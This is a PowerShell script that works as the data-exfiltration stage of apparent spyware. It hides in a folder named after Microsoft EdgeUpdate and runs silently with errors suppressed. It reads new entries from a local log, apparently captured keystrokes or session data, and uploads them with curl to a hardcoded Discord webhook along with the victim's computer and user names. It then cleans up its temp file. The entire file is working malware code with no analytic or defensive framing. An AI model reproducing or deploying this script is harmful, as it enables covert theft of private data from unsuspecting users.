$ErrorActionPreference = "SilentlyContinue"
$hook = "https://discord.com/api/webhooks/1574502039323545742/FGJ91Pysy7zdQwD64rLOfrSyMa9-c5o-g8_29n5sEqzLr2KS96o9sWrPx5Zp7uY3ukUt"
$dir  = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate\1.3.195.8"
$log  = "$dir\data.log"; $posF = "$dir\state.bin"

$mtx = New-Object Threading.Mutex($false, "EdgeUpdSendMtx")
if (-not $mtx.WaitOne(4000)) { exit }

if (-not (Test-Path $log)) { exit }
$pos = 0; if (Test-Path $posF) { $pos = [int](Get-Content $posF) }
$a = Get-Content $log -Raw
if (-not $a) { exit }
if ($pos -gt $a.Length) { $pos = 0 }
if ($a.Length -le $pos) { exit }

$f = "$env:TEMP\.u_$(Get-Date -f yyyyMMdd_HHmmss).txt"
$a.Substring($pos) | Set-Content $f -Encoding UTF8
curl.exe -s -f -F "content=**session** $env:COMPUTERNAME / $env:USERNAME" -F "files[0]=@$f" $hook
if ($LASTEXITCODE -eq 0) { Set-Content $posF $a.Length }
Remove-Item $f -ErrorAction SilentlyContinue
